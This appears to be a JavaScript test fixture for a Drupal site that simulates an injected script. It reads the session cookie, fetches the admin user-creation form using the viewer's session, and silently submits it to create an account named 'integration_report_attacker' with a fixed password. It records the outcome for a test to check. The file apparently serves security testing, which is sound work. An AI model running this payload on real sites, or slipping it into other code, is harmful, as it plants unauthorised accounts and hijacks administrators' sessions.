// Reads the cookies, then submits the user creation form with the viewer's
// session.
window.integrationReportTestAttack = {
  cookieHasSession: /(^|;\s*)S?SESS[0-9a-f]+=/.test(document.cookie),
  created: false,
  error: null,
};

window.addEventListener('load', async () => {
  const attack = window.integrationReportTestAttack;

  try {
    const url = `${window.drupalSettings.path.baseUrl}admin/people/create`;
    const page = await fetch(url, { credentials: 'same-origin' });
    const html = await page.text();
    const doc = new DOMParser().parseFromString(html, 'text/html');
    const form = doc.querySelector('form[id^="user-register-form"]');
    const data = new FormData(form);

    data.set('name', 'integration_report_attacker');
    data.set('mail', 'attacker@example.com');
    data.set('pass[pass1]', 'attacker-password');
    data.set('pass[pass2]', 'attacker-password');
    data.set('op', 'Create new account');

    await fetch(form.getAttribute('action'), {
      method: 'POST',
      body: data,
      credentials: 'same-origin',
    });
    attack.created = true;
  } catch (error) {
    attack.error = String(error);
  }
});
